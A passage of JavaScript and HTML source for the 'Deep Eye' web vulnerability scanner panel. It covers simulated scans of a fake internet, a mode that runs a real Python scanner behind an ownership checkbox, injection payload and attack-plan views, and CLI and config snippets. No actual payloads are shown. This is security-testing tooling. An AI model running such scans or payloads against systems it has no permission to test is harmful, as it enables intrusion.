        <div class="row deep-eye-tabs" role="tablist">
          <button type="button" class="ib on" role="tab" aria-selected="true" data-de-tab="scan">🔎 Scan</button>
          <button type="button" class="ib" role="tab" aria-selected="false" data-de-tab="real" hidden>🐍 Real</button>
          <button type="button" class="ib" role="tab" aria-selected="false" data-de-tab="payloads">🧪 Payloads</button>
          <button type="button" class="ib" role="tab" aria-selected="false" data-de-tab="plan">🗺 Plan</button>
          <button type="button" class="ib" role="tab" aria-selected="false" data-de-tab="proxy">🛰 Proxy</button>
          <button type="button" class="ib" role="tab" aria-selected="false" data-de-tab="report">📄 Report</button>
          <button type="button" class="ib" role="tab" aria-selected="false" data-de-tab="review">📋 Review</button>
        </div>

        <div data-de-panel="real" hidden>
          <div class="card">
            <div class="row" style="gap:10px;align-items:center;flex-wrap:wrap">
              <b>Upstream Deep Eye</b>
              <span class="small mute" data-de-real-version role="status"></span>
              <span style="flex:1"></span>
              <button type="button" class="ib" data-de-real-refresh title="Check the installation again">Re-check</button>
            </div>
            <div class="small mute" style="margin-top:6px" data-de-real-status role="status">Checking the installation…</div>
            <div class="small" data-de-real-blocked role="status" style="margin-top:6px"></div>
            <pre class="deep-eye-pre" data-de-real-install hidden></pre>
          </div>
          <div class="card">
            <label for="deep-eye-real-target"><b>Target</b></label>
            <div class="row deep-eye-scan-row">
              <input id="deep-eye-real-target" type="text" spellcheck="false" autocomplete="off" placeholder="https://a-site-you-own.example">
            </div>
            <div class="row" style="gap:14px;margin-top:10px;flex-wrap:wrap;align-items:center">
              <label class="small">Formats <input data-de-real-formats value="json" size="16" spellcheck="false" title="json, html, csv, sarif, junit, xlsx…"></label>
              <label class="small"><input type="checkbox" data-de-real-verbose> Verbose</label>
              <label class="small" title="The tool asks its AI provider for payloads; without a key that fails and retries on every check"><input type="checkbox" data-de-real-noai checked> Skip AI payload generation</label>
              <label class="small">Baseline to retest <input data-de-real-retest placeholder="baseline.json" size="16" spellcheck="false"></label>
            </div>
            <div class="row" style="gap:14px;margin-top:8px;flex-wrap:wrap;align-items:center">
              <label class="small" style="flex:1;min-width:min(100%,320px)">Natural-language scope <input data-de-real-scope placeholder="only /api/* no /logout host target.example" spellcheck="false"></label>
            </div>
            <label class="small" style="display:flex;gap:8px;align-items:flex-start;margin-top:12px">
              <input type="checkbox" data-de-real-auth style="margin-top:3px">
              <span>I own this system, or I have written permission from its owner to test it.</span>
            </label>
            <div class="small mute" style="margin-top:6px">The real tool sends real requests to a real host. It runs the Python program in <code>tools/deep-eye</code> on this PC; no report is invented, and nothing is sent to the fake internet.</div>
            <div class="row" style="gap:8px;margin-top:12px;flex-wrap:wrap;align-items:center">
              <button type="button" class="pri" data-de-real-run>Run upstream scan</button>
              <span class="small mute" data-de-real-run-status role="status"></span>
            </div>
          </div>
          <pre class="deep-eye-pre" data-de-real-log hidden></pre>
          <div class="card">
            <div class="row" style="gap:10px;align-items:center;flex-wrap:wrap">
              <b>Reports the tool wrote</b>
              <button type="button" class="ib" data-de-real-reports>Refresh list</button>
            </div>
            <div class="small mute" style="margin-top:6px" data-de-real-reports-note role="status"></div>
            <div data-de-real-report-list></div>
          </div>
        </div>

        <div data-de-panel="scan">
          <div class="card">
            <label for="deep-eye-target"><b>Target</b></label>
            <div class="row deep-eye-scan-row">
              <input id="deep-eye-target" type="text" spellcheck="false" autocomplete="off" placeholder="e.g. midnight-ramen.shop" aria-describedby="deep-eye-target-note">
              <button type="button" class="ib" data-de-random>Random target</button>
              <button type="button" class="pri" data-de-run>Start scan</button>
            </div>
            <div class="row" style="gap:10px;margin-top:10px;flex-wrap:wrap;align-items:center">
              <label class="small" title="Keep only what is new since the last pass on this host"><input type="checkbox" data-de-retest> Retest against the last scan of this host</label>
              <label class="small">or baseline report <input type="file" accept=".json,application/json" data-de-baseline></label>
            </div>
            <div class="small mute" id="deep-eye-target-note" role="status">Every address is a simulated site on this app's own fake internet. The pass runs inside this page and sends nothing anywhere.</div>
          </div>
          <div class="deep-eye-progress small mute" role="status" data-de-progress hidden></div>
          <p class="small mute" data-de-scan-count role="status"></p>
          <div class="small" data-de-retest-summary role="status"></div>
          <div data-de-scan-results></div>
          <div class="row deep-eye-pages" data-de-scan-actions hidden>
            <button type="button" class="ib" data-de-to-review>Open in Review</button>
            <button type="button" class="ib" data-de-to-plan>Plan the follow-up</button>
            <button type="button" class="ib" data-de-download>Download JSON report</button>
          </div>
        </div>

        <div data-de-panel="payloads" hidden>
          <div class="card">
            <div class="deep-eye-toolbar">
              <label>Vulnerability
                <select data-de-class>${CLASSES.map(item => '<option value="' + item.id + '">' + escape(item.name) + '</option>').join('')}</select>
              </label>
              <label>Lands in
                <select data-de-context>${CONTEXTS.map(pair => '<option value="' + pair[0] + '">' + pair[1] + '</option>').join('')}</select>
              </label>
              <label>Encoding
                <select data-de-encoding>${ENCODINGS.map(pair => '<option value="' + pair[0] + '">' + pair[1] + '</option>').join('')}</select>
              </label>
              <label>Parameter
                <input class="deep-eye-param" data-de-param value="id" spellcheck="false" autocomplete="off" size="10">
              </label>
            </div>
            <div class="small mute" data-de-class-note style="margin-top:10px"></div>
          </div>
          <div class="card">
            <div class="row" style="gap:10px;flex-wrap:wrap;align-items:center">
              <label class="small">AI provider <select data-de-model></select></label>
              <button type="button" class="ib" data-de-ai>✨ Generate variants with the model</button>
              <span class="small mute" data-de-ai-status role="status"></span>
            </div>
            <div class="small mute" style="margin-top:8px">Upstream routes one request across eleven providers (OpenAI, Claude, Gemini, Groq, Mistral, OpenRouter, Ollama and more) and falls back down the list. This panel offers the models installed here, and the offline catalogue below is the fallback when none answer.</div>
          </div>
          <p class="small mute" data-de-payload-count role="status"></p>
          <div data-de-payloads></div>
          <button type="button" class="ib" data-de-copy-all>Copy every payload</button>
        </div>

        <div data-de-panel="plan" hidden>
          <p class="small mute" data-de-plan-note role="status"></p>
          <div data-de-plan></div>
        </div>

        <div data-de-panel="proxy" hidden>
          <div class="card">
            <div class="row" style="gap:10px;flex-wrap:wrap;align-items:center">
              <b>Browser crawl</b>
              <label class="small">Depth <select data-de-depth><option>1</option><option>2</option><option selected>2</option><option>3</option></select></label>
              <button type="button" class="ib" data-de-crawl>Follow links</button>
              <span class="small mute" data-de-crawl-status role="status">Renders the target and follows the links it prints, the way a headless browser would.</span>
            </div>
          </div>
          <p class="small mute" data-de-traffic-count role="status"></p>
          <div data-de-traffic></div>
          <div class="card" data-de-replay hidden>
            <div class="row" style="gap:8px;align-items:center;flex-wrap:wrap">
              <b data-de-replay-path></b>
              <button type="button" class="ib" data-de-replay-run>Replay request</button>
            </div>
            <pre class="deep-eye-pre" data-de-replay-body></pre>
          </div>
        </div>

        <div data-de-panel="report" hidden>
          <div class="card">
            <div class="deep-eye-toolbar">
              <label>Compliance <select data-de-framework>${FRAMEWORKS.map(pair => '<option value="' + pair[0] + '">' + pair[1] + '</option>').join('')}</select></label>
            </div>
            <div class="row" style="gap:14px;flex-wrap:wrap;margin-top:10px">
              ${[['json', 'JSON'], ['html', 'HTML'], ['csv', 'CSV'], ['sarif', 'SARIF'], ['junit', 'JUnit']].map(pair =>
                '<label class="small"><input type="checkbox" data-de-format value="' + pair[0] + '"' + (pair[0] === 'json' || pair[0] === 'html' ? ' checked' : '') + '> ' + pair[1] + '</label>').join('')}
            </div>
            <div class="row" style="gap:8px;margin-top:12px;flex-wrap:wrap">
              <button type="button" class="pri" data-de-export>Download report</button>
              <span class="small mute" data-de-report-status role="status"></span>
            </div>
          </div>
          <div data-de-compliance></div>
          <div class="card">
            <b>Upstream CLI</b>
            <p class="small mute" style="margin:6px 0">The Python tool behind this panel (Python 3.8+, <code>config/config.yaml</code> for provider keys). The same pass, outside this app, is one command:</p>
            <pre class="deep-eye-pre" data-de-cli></pre>
            <div class="row" style="gap:8px;flex-wrap:wrap">
              <button type="button" class="ib" data-de-copy-cli>Copy command</button>
              <button type="button" class="ib" data-de-copy-config>Copy config snippet</button>
            </div>
            <p class="small mute" style="margin-top:10px">What maps to what: this panel's scans and retests are <code>-u</code> and <code>--retest-new</code>, the review tab is <code>--diff</code>, the report tab is <code>--formats</code>, the payload tab is <code>vulnerability_scanner.payload_generation</code>, and the plan tab is <code>ai_planner</code>.</p>
          </div>
        </div>

        <div data-de-panel="review" hidden>
          <div class="deep-eye-grid">
            <div class="card">
              <label for="deep-eye-current"><b>Current report</b></label>
              <input id="deep-eye-current" type="file" accept=".json,application/json" aria-describedby="deep-eye-current-status">
              <div class="small mute" id="deep-eye-current-status" role="status">Choose a JSON report up to 10 MB.</div>
            </div>
            <div class="card">
              <label for="deep-eye-baseline"><b>Baseline report</b> <span class="small mute">(optional)</span></label>
              <input id="deep-eye-baseline" type="file" accept=".json,application/json" aria-describedby="deep-eye-baseline-status">
              <div class="small mute" id="deep-eye-baseline-status" role="status"></div>
            </div>
          </div>
          <p class="small mute" data-de-note role="status"></p>
          <div data-de-review hidden>
            <div class="deep-eye-toolbar">
              <label>Severity
                <select data-de-severity><option value="">All severities</option>
                  ${levels.map(level => '<option>' + level + '</option>').join('')}
                </select>
              </label>
              <label data-de-change-label>Change
                <select data-de-change><option value="">All changes</option>
                  ${Object.entries(changes).map(([key, label]) => '<option value="' + key + '">' + label + '</option>').join('')}
                </select>
              </label>
            </div>
            <p class="small mute" data-de-count role="status"></p>
            <div data-de-results></div>
            <div class="row deep-eye-pages" data-de-pages hidden>
              <button type="button" class="ib" data-de-prev>Previous</button>
              <button type="button" class="ib" data-de-next>Next</button>
            </div>
          </div>
          <button type="button" class="ib" data-de-clear hidden>Clear reports</button>
        </div>
      </section>`;

    const query = selector => host.querySelector(selector);
    const panels = Array.from(host.querySelectorAll('[data-de-panel]'));
    const tabs = Array.from(host.querySelectorAll('[data-de-tab]'));

    /* which tabs belong to which Deep Eye: the simulated one scans this app's fake internet,
       the real one drives the upstream Python tool */
    const TAB_MODE = { scan: 'fake', real: 'real', payloads: 'both', plan: 'fake', proxy: 'fake', report: 'both', review: 'both' };
    let mode = 'fake';
    const available = name => (TAB_MODE[name] || 'both') === 'both' || TAB_MODE[name] === mode;

    function showTab(name) {
      if (!available(name)) name = mode === 'real' ? 'real' : 'scan';
      tabs.forEach(tab => {
        const on = tab.dataset.deTab === name;
        tab.hidden = !available(tab.dataset.deTab);
        tab.classList.toggle('on', on);
        tab.setAttribute('aria-selected', String(on));
      });
      panels.forEach(panel => { panel.hidden = panel.dataset.dePanel !== name; });
    }
    tabs.forEach(tab => { tab.onclick = () => showTab(tab.dataset.deTab); });

    function setMode(next) {
      mode = next === 'real' ? 'real' : 'fake';
      try { ls.set('deepeye:mode', mode); } catch (e) { }
      host.querySelectorAll('[data-de-mode]').forEach(button => {
        const on = button.dataset.deMode === mode;
        button.classList.toggle('on', on);
        button.setAttribute('aria-pressed', String(on));
      });
      showTab(mode === 'real' ? 'real' : 'scan');
      if (mode === 'real') realRefresh();
    }
    host.querySelectorAll('[data-de-mode]').forEach(button => { button.onclick = () => setMode(button.dataset.deMode); });

    function copy(text) {
      if (!text) return;
      if (A.copy) { A.copy(text); return; }
      try { navigator.clipboard.writeText(text); } catch (e) { }
    }

    /* ---------------- review ---------------- */
    const severity = query('[data-de-severity]');
    const change = query('[data-de-change]');
    const slots = Object.fromEntries(['current', 'baseline'].map(name => [name, {
      input: query('#deep-eye-' + name),
      status: query('#deep-eye-' + name + '-status'),
      report: null,
      revision: 0
    }]));
    let rows = [];
    let page = 0;

    function showPage() {
      const matches = rows.filter(row => (!severity.value || row.severity === severity.value) &&
        (!change.value || row.change === change.value));
      const start = page * pageSize;
      const end = Math.min(start + pageSize, matches.length);
      query('[data-de-count]').textContent = matches.length
        ? 'Showing ' + (start + 1) + ' to ' + end + ' of ' + matches.length + ' findings'
        : rows.length ? 'No findings match these filters.' : 'The current report has no reviewable findings.';
      query('[data-de-results]').innerHTML = matches.slice(start, end).map(row => `
        <details class="card deep-eye-finding">
          <summary><b>${escape(row.type)}</b>
            <span class="deep-eye-severity" data-level="${row.severity}">${row.severity}</span>
            ${row.change ? '<span class="small mute">' + changes[row.change] + '</span>' : ''}
          </summary>
          <div class="small mute deep-eye-location">${escape(row.location)}${row.parameter ? ' · ' + escape(row.parameter) : ''}</div>
          ${row.change === 'changed' ? '<p class="small">Previous severity: ' + row.previousSeverity + '</p>' : ''}
          <p class="deep-eye-remediation"><b>Remediation</b><br>${escape(row.remediation || 'None provided in the report.')}</p>
        </details>`).join('');
      query('[data-de-pages]').hidden = matches.length <= pageSize;
      query('[data-de-prev]').disabled = page === 0;
      query('[data-de-next]').disabled = end >= matches.length;
    }

    function refresh() {
      const current = slots.current.report;
      const baseline = slots.baseline.report;
      const separateTargets = current?.target && baseline?.target && current.target.key !== baseline.target.key;
      const canCompare = Boolean(current && baseline && !separateTargets && !current.skipped && !baseline.skipped);
      const note = query('[data-de-note]');
      if (current && baseline) {
        note.textContent = separateTargets ? 'The reports name different targets. Showing the current report only.'
          : !canCompare ? 'Comparison is unavailable because at least one report has incomplete findings.'
          : 'Absent findings were present in the baseline but are missing from the current report. Verify them before closing.';
      } else {
        note.textContent = baseline ? 'Choose a current report to compare against the baseline.' : '';
      }
      query('[data-de-clear]').hidden = !Object.values(slots).some(slot => slot.input.files.length || slot.report);
      query('[data-de-review]').hidden = !current;
      query('[data-de-change-label]').hidden = !canCompare;
      rows = current ? compare(current, canCompare ? baseline : null) : [];
      page = 0;
      severity.value = change.value = '';
      showPage();
    }

    function adopt(summary, label) {
      const slot = slots.current;
      slot.revision++;
      slot.input.value = '';
      slot.report = summary;
      slot.status.textContent = summary.findings.size + ' distinct findings' +
        (summary.skipped ? ' · ' + summary.skipped + ' entries missing a type or HTTP(S) URL' : '') +
        (summary.target ? ' · ' + summary.target.label : '') + (label ? ' · ' + label : '');
      refresh();
    }

    for (const slot of Object.values(slots)) {
      slot.input.onchange = async () => {
        const file = slot.input.files[0];
        const revision = ++slot.revision;
        slot.report = null;
        slot.status.textContent = file ? 'Reading report…' : '';
        refresh();
        if (!file) return;
        try {
          if (file.size > 10_000_000) throw new Error('Choose a JSON report up to 10 MB.');
          const report = readReport(await file.text());
          if (revision !== slot.revision) return;
          slot.report = report;
          slot.status.textContent = report.findings.size + ' distinct findings' +
            (report.skipped ? ' · ' + report.skipped + ' entries missing a type or HTTP(S) URL' : '') +
            (report.target ? ' · ' + report.target.label : '');
        } catch (error) {
          if (revision !== slot.revision) return;
          slot.status.textContent = error.message || 'The report could not be read.';
        }
        refresh();
      };
    }
    query('[data-de-clear]').onclick = () => {
      for (const [name, slot] of Object.entries(slots)) {
        slot.revision++;
        slot.input.value = '';
        slot.report = null;
        slot.status.textContent = name === 'current' ? 'Choose a JSON report up to 10 MB.' : '';
      }
      refresh();
      slots.current.input.focus();
    };
    severity.onchange = change.onchange = () => { page = 0; showPage(); };
    query('[data-de-prev]').onclick = () => { page--; showPage(); };
    query('[data-de-next]').onclick = () => { page++; showPage(); };

    /* ---------------- shared scan state ---------------- */
    const targetInput = query('#deep-eye-target');
    const runButton = query('[data-de-run]');
    const progress = query('[data-de-progress]');
    const scanCount = query('[data-de-scan-count]');
    const scanResults = query('[data-de-scan-results]');
    const scanActions = query('[data-de-scan-actions]');
    const retestBox = query('[data-de-retest]');
    const baselineFile = query('[data-de-baseline]');
    const retestSummary = query('[data-de-retest-summary]');
    let busy = false;
    let lastReport = null;
    let lastSite = null;
    let traffic = [];
    let lastBaseline = null;
    let baselineFileReport = null;

    retestBox.checked = true;

    function siteFor(raw) {
      const value = clean(raw);
      if (!value) return null;
      try {
        const hit = A.cyberWeb && A.cyberWeb.resolve(value);
        return hit && hit.site ? hit.site : null;
      } catch (e) {
        return null;
      }
    }

    const storeKey = host => 'deepeye:baseline:' + host;

    function storedBaseline(host) {
      try {
        const raw = ls.get(storeKey(host), '');
        return raw ? readReport(raw) : null;
      } catch (e) {
        return null;
      }
    }

    const keyOf = item => item.type + '|' + (endpoint(item.url) || { label: item.url }).label + '|' + (item.parameter || '');

    function paintScan(result, diff) {
      lastReport = result.report;
      scanActions.hidden = false;
      const findings = result.report.vulnerabilities;
      const fresh = new Set(diff ? diff.added.map(keyOf) : []);
      scanCount.textContent = result.checks + ' checks against ' + result.report.target + ' produced ' + findings.length + ' findings over ' + result.paths.length + ' discovered paths.';
      retestSummary.innerHTML = diff
        ? '<b>Retest:</b> ' + diff.added.length + ' new · ' + diff.absent.length + ' no longer found · ' + diff.unchanged + ' unchanged' +
          (diff.baselineLabel ? ' <span class="mute">(baseline: ' + escape(diff.baselineLabel) + ')</span>' : '')
        : '';
      scanResults.innerHTML = findings.length
        ? findings.map(item => `
          <details class="card deep-eye-finding">
            <summary><b>${escape(item.type)}</b>
              <span class="deep-eye-severity" data-level="${item.severity}">${item.severity}</span>
              ${fresh.has(keyOf(item)) ? '<span class="small mute">New</span>' : ''}
            </summary>
            <div class="small mute deep-eye-location">${escape(item.url)}${item.parameter ? ' · ' + escape(item.parameter) : ''}</div>
            ${item.evidence ? '<p class="small">' + escape(item.evidence) + '</p>' : ''}
            <p class="deep-eye-remediation"><b>Remediation</b><br>${escape(item.remediation || 'None recorded.')}</p>
          </details>`).join('')
        : '<p class="small mute">Nothing answered. Try another address on the fake internet.</p>';
    }

    function diffAgainst(result) {
      const baseline = baselineFileReport || (retestBox.checked ? storedBaseline(result.report.target.replace(/^https?:\/\//, '').replace(/\/$/, '')) : null);
      if (!baseline) {
        lastBaseline = null;
        return null;
      }
      const current = readReport(JSON.stringify(result.report));
      const rowsNow = compare(current, baseline);
      const added = rowsNow.filter(row => row.change === 'added').map(row => ({ type: row.type, url: row.location, parameter: row.parameter, severity: row.severity }));
      const absent = rowsNow.filter(row => row.change === 'absent');
      const unchanged = rowsNow.filter(row => row.change === 'unchanged' || row.change === 'changed').length;
      lastBaseline = baseline;
      return {
        added: added.map(item => ({ ...item, url: (endpoint(item.url) || { label: item.url }).label + '/' })),
        absent, unchanged, baselineLabel: baseline.target ? baseline.target.label : 'a file'
      };
    }

    async function startScan() {
      if (busy) return;
      const site = siteFor(targetInput.value);
      if (!site) {
        progress.hidden = false;
        progress.textContent = 'Type an address such as midnight-ramen.shop, or press Random target.';
        return;
      }
      busy = true;
      lastSite = site;
      runButton.disabled = true;
      scanActions.hidden = true;
      scanResults.innerHTML = '';
      scanCount.textContent = '';
      retestSummary.textContent = '';
      traffic = [];
      progress.hidden = false;
      try {
        const result = await scan(site, async (label, index) => {
          progress.textContent = 'Check ' + index + ' · ' + label + '…';
          await pause(150);
        }, traffic);
        progress.textContent = 'Finished ' + result.checks + ' checks against ' + site.host + '.';
        const diff = diffAgainst(result);
        paintScan(result, diff);
        paintTraffic();
        paintPlan();
        paintCompliance();
        paintCli();
        try { ls.set(storeKey(site.host), JSON.stringify(result.report)); } catch (e) { }
      } catch (error) {
        progress.textContent = 'The scan could not finish: ' + (error.message || error);
      }
      busy = false;
      runButton.disabled = false;
    }

    runButton.onclick = startScan;
    targetInput.onkeydown = event => { if (event.key === 'Enter') { event.preventDefault(); startScan(); } };
    query('[data-de-random]').onclick = () => {
      try {
        const site = A.cyberWeb && A.cyberWeb.random();
        if (site) targetInput.value = site.host;
      } catch (e) { }
    };
    baselineFile.onchange = async () => {
      const file = baselineFile.files[0];
      baselineFileReport = null;
      if (!file) return;
      try { baselineFileReport = readReport(await file.text()); retestSummary.textContent = 'Baseline loaded from ' + file.name + '.'; }
      catch (error) { retestSummary.textContent = error.message || 'That baseline could not be read.'; }
    };
    query('[data-de-to-review]').onclick = () => {
      if (!lastReport) return;
      adopt(readReport(JSON.stringify(lastReport)), 'scanned here');
      showTab('review');
    };
    query('[data-de-to-plan]').onclick = () => { paintPlan(); showTab('plan'); };
    query('[data-de-download]').onclick = () => {
      if (!lastReport) return;
      const name = clean(lastReport.target).replace(/^https?:\/\//, '').replace(/[^a-z0-9.]/gi, '-');
      download('deep-eye-' + name + '.json', JSON.stringify(lastReport, null, 2), 'application/json');
    };

    /* ---------------- plan ---------------- */
    const planNote = query('[data-de-plan-note]');
    const planBody = query('[data-de-plan]');

    function paintPlan() {
      if (!lastReport) {
        planNote.textContent = 'Run a scan first: the plan is built from what the pass found, cheapest route first.';
        planBody.innerHTML = '';
        return;
      }
      const plan = attackPlan(lastReport, lastSite ? lastSite.sec : null);
      planNote.innerHTML = '<b>' + plan.steps.length + ' steps</b> · about <b>' + plan.budget + ' requests</b> · roughly <b>' +
        plan.minutes + ' minutes</b> at the pace of a careful tester' + (plan.tier ? ' · target tier <b>' + escape(plan.tier) + '</b>' : '') + '.';
      planBody.innerHTML = plan.steps.map(step => `
        <div class="card deep-eye-step">
          <div class="row" style="gap:8px;align-items:baseline;flex-wrap:wrap">
            <b>${step.n}. ${escape(step.title)}</b>
            <span class="small mute">${step.requests} request${step.requests === 1 ? '' : 's'} · ${step.minutes} min</span>
          </div>
          <p class="small" style="margin:6px 0">${escape(step.why)}</p>
          <pre class="deep-eye-pre">${escape(step.action)}</pre>
        </div>`).join('');
    }

    /* ---------------- proxy and browser crawl ---------------- */
    const crawlStatus = query('[data-de-crawl-status]');
    const trafficCount = query('[data-de-traffic-count]');
    const trafficBody = query('[data-de-traffic]');
    const replayCard = query('[data-de-replay]');
    const replayPath = query('[data-de-replay-path]');
    const replayBody = query('[data-de-replay-body]');
    let replayTarget = null;

    function paintTraffic() {
      trafficCount.textContent = traffic.length
        ? traffic.length + ' requests captured. Pick a row to read the response, then replay it.'
        : 'No traffic yet. A scan or a crawl fills this log.';
      trafficBody.innerHTML = traffic.length
        ? '<table class="deep-eye-table"><tr><th>#</th><th>Method</th><th>Path</th><th>Status</th><th>Type</th><th>Bytes</th><th>ms</th></tr>' +
          traffic.map((item, index) => '<tr data-de-row="' + index + '" class="' + (item.status >= 400 ? 'deep-eye-bad' : '') + '">' +
            '<td>' + (index + 1) + '</td><td>' + item.method + '</td><td class="deep-eye-mono">' + escape(item.path) + '</td>' +
            '<td>' + item.status + '</td><td>' + escape(item.type) + '</td><td>' + item.size + '</td><td>' + item.ms + '</td></tr>').join('') +
          '</table>'
        : '';
    }

    trafficBody.onclick = event => {
      const row = event.target.closest('[data-de-row]');
      if (!row) return;
      const item = traffic[Number(row.dataset.deRow)];
      if (!item) return;
      replayTarget = item.path;
      replayCard.hidden = false;
      replayPath.textContent = 'GET ' + item.path + ' → ' + item.status;
      replayBody.textContent = 'HTTP/1.1 ' + item.status + '\ncontent-type: ' + item.type + '\ncontent-length: ' + item.size + '\n\n' + String(item.body).slice(0, 2000);
    };

    query('[data-de-replay-run]').onclick = () => {
      if (!lastSite || !replayTarget) return;
      const get = makeClient(lastSite, traffic);
      const response = get(replayTarget);
      replayPath.textContent = 'GET ' + replayTarget + ' → ' + (response.status || 0);
      replayBody.textContent = 'HTTP/1.1 ' + (response.status || 0) + '\ncontent-type: ' + (response.type || 'unknown') + '\n\n' + String(response.body || '').slice(0, 2000);
      paintTraffic();
    };

    query('[data-de-crawl]').onclick = async () => {
      if (busy) return;
      const site = siteFor(targetInput.value);
      if (!site) { crawlStatus.textContent = 'Set a target on the Scan tab first.'; return; }
      busy = true;
      lastSite = site;
      const depth = Number(query('[data-de-depth]').value) || 2;
      crawlStatus.textContent = 'Crawling…';
      try {
        const result = await crawl(site, depth, traffic, async label => { crawlStatus.textContent = label + '…'; await pause(140); });
        crawlStatus.textContent = 'Crawl finished: ' + result.routes.length + ' pages rendered, ' + result.found + ' routes found at depth ' + depth + '.';
        paintTraffic();
      } catch (error) {
        crawlStatus.textContent = 'The crawl stopped: ' + (error.message || error);
      }
      busy = false;
    };

    /* ---------------- report and compliance ---------------- */
    const frameworkSelect = query('[data-de-framework]');
    const reportStatus = query('[data-de-report-status]');
    const complianceBody = query('[data-de-compliance]');
    const cliBody = query('[data-de-cli]');

    function exportable() {
      if (lastReport) return lastReport;
      const summary = slots.current.report;
      if (!summary) return null;
      return {
        target: summary.target ? summary.target.label : '',
        scanner: 'Deep Eye · reviewed report',
        generated: new Date().toISOString(),
        checks: 0,
        vulnerabilities: Array.from(summary.findings.values(), item => ({
          type: item.type, url: item.location, parameter: item.parameter,
          severity: item.severity, evidence: '', remediation: item.remediation
        }))
      };
    }

    function paintCompliance() {
      const report = exportable();
      if (!report) {
        complianceBody.innerHTML = '<p class="small mute">Scan a target, or load a report in Review, to map its findings to controls.</p>';
        return;
      }
      const rows = complianceRows(report, frameworkSelect.value);
      const label = (FRAMEWORKS.find(pair => pair[0] === frameworkSelect.value) || FRAMEWORKS[0])[1];
      complianceBody.innerHTML = '<div class="card"><b>' + escape(label) + '</b>' +
        (rows.length
          ? '<table class="deep-eye-table" style="margin-top:8px"><tr><th>Requirement</th><th>Findings</th></tr>' +
            rows.map(row => '<tr><td class="deep-eye-mono">' + escape(row.ref) + '</td><td>' + row.count + '</td></tr>').join('') + '</table>'
          : '<p class="small mute" style="margin:8px 0 0">No mapped requirements for this framework: every finding is informational.</p>') +
        '</div>';
    }

    function cliText() {
      const target = clean(targetInput.value) || (lastReport ? clean(lastReport.target) : 'https://target.example');
      const url = /^https?:\/\//.test(target) ? target : 'https://' + target;
      const formats = Array.from(host.querySelectorAll('[data-de-format]:checked')).map(box => box.value);
      const list = formats.length ? formats.join(',') : 'json';
      const retest = retestBox.checked ? ' --retest-new baseline.json' : '';
      return 'python deep_eye.py -u ' + url + ' --formats ' + list + retest + ' -v';
    }

    function paintCli() {
      cliBody.textContent = cliText();
    }

    query('[data-de-export]').onclick = () => {
      const report = exportable();
      if (!report) { reportStatus.textContent = 'Nothing to export yet: scan a target or load a report in Review.'; return; }
      const checked = Array.from(host.querySelectorAll('[data-de-format]:checked')).map(box => box.value);
      if (!checked.length) { reportStatus.textContent = 'Tick at least one format.'; return; }
      const name = clean(report.target).replace(/^https?:\/\//, '').replace(/[^a-z0-9.]/gi, '-') || 'deep-eye';
      const framework = frameworkSelect.value;
      for (const format of checked) {
        if (format === 'json') download('deep-eye-' + name + '.json', JSON.stringify(Object.assign({}, report, { compliance: { framework, rows: complianceRows(report, framework) } }), null, 2), 'application/json');
        if (format === 'html') download('deep-eye-' + name + '.html', buildHtml(report, framework), 'text/html');
        if (format === 'csv') download('deep-eye-' + name + '.csv', buildCsv(report), 'text/csv');
        if (format === 'sarif') download('deep-eye-' + name + '.sarif', JSON.stringify(buildSarif(report), null, 2), 'application/sarif+json');
        if (format === 'junit') download('deep-eye-' + name + '.xml', buildJunit(report), 'application/xml');
      }
      reportStatus.textContent = 'Saved ' + checked.length + ' file' + (checked.length === 1 ? '' : 's') + ' to your downloads.';
    };

    frameworkSelect.onchange = () => { paintCompliance(); paintCli(); };
    host.querySelectorAll('[data-de-format]').forEach(box => { box.onchange = paintCli; });
    retestBox.onchange = paintCli;
    targetInput.addEventListener('input', paintCli);
    query('[data-de-copy-cli]').onclick = () => copy(cliBody.textContent);
    query('[data-de-copy-config]').onclick = () => copy([
      'scanner:',
      '  target_url: "' + ((clean(targetInput.value) || 'target.example').indexOf('http') === 0 ? clean(targetInput.value) : 'https://' + clean(targetInput.value)) + '"',
      '  default_threads: 5',
      '  default_depth: 2',
      'vulnerability_scanner:',
      '  enabled_checks: [sql_injection, xss, ssrf, cors_csp, jwt_deep, idor, graphql_deep]',
      '  payload_generation:',
      '    use_ai: true',
      '    context_aware: true',
      'reporting:',
      '  formats: [' + (Array.from(host.querySelectorAll('[data-de-format]:checked')).map(box => box.value).join(', ') || 'json') + ']',
      '  dedupe: true'
    ].join('\n'));

    /* ---------------- payloads ---------------- */
    const classSelect = query('[data-de-class]');
    const contextSelect = query('[data-de-context]');
    const encodingSelect = query('[data-de-encoding]');
    const paramInput = query('[data-de-param]');
    const classNote = query('[data-de-class-note]');
    const payloadCount = query('[data-de-payload-count]');
    const payloadBody = query('[data-de-payloads]');
    const modelSelect = query('[data-de-model]');
    const aiButton = query('[data-de-ai]');
    const aiStatus = query('[data-de-ai-status]');
    let payloadText = '';
    let aiPayloads = [];

    function modelOptions() {
      const select = document.getElementById('model');
      const options = select ? Array.from(select.options).map(option => option.value).filter(Boolean) : [];
      return options.length ? options : [];
    }

    function fillModels() {
      const options = modelOptions();
      modelSelect.innerHTML = options.length
        ? '<option value="">Auto (the model this app is set to)</option>' +
          options.map(name => '<option value="' + escape(name) + '">' + escape(name) + (A.ai && A.ai.isCloud(name) ? ' · cloud' : ' · on this PC') + '</option>').join('')
        : '<option value="">No model list loaded</option>';
    }

    function generate() {
      const item = CLASSES.find(entry => entry.id === classSelect.value) || CLASSES[0];
      const param = clean(paramInput.value) || 'id';
      const contextLabel = (CONTEXTS.find(pair => pair[0] === contextSelect.value) || CONTEXTS[0])[1].toLowerCase();
      classNote.textContent = 'These land in ' + item.where + '. Use them only on a system you own or have written permission to test.';
      const built = item.payloads.map(entry => ({
        value: place(encode(entry.text, encodingSelect.value), contextSelect.value),
        note: entry.note
      })).concat(aiPayloads);
      payloadText = built.map(entry => entry.value).join('\n');
      payloadCount.textContent = built.length + ' payloads for ' + item.name.toLowerCase() + ' as a ' + contextLabel + ', ' +
        (ENCODINGS.find(pair => pair[0] === encodingSelect.value) || ENCODINGS[0])[1].toLowerCase() + '.' +
        (aiPayloads.length ? ' ' + aiPayloads.length + ' of them came from this PC’s model.' : '');
      payloadBody.innerHTML = built.map((entry, index) => `
        <div class="card deep-eye-payload">
          <div class="deep-eye-payload-body">
            <code>${escape(entry.value)}</code>
            <p class="small mute" style="margin:6px 0 0">${escape(entry.note)}</p>
            <p class="small mute" style="margin:4px 0 0">Sent as <code>${escape(param)}</code> in a ${escape(contextLabel)}.</p>
          </div>
          <button type="button" class="ib" data-de-copy="${index}" title="Copy this payload">Copy</button>
        </div>`).join('');
      payloadBody.querySelectorAll('[data-de-copy]').forEach(button => {
        button.onclick = () => {
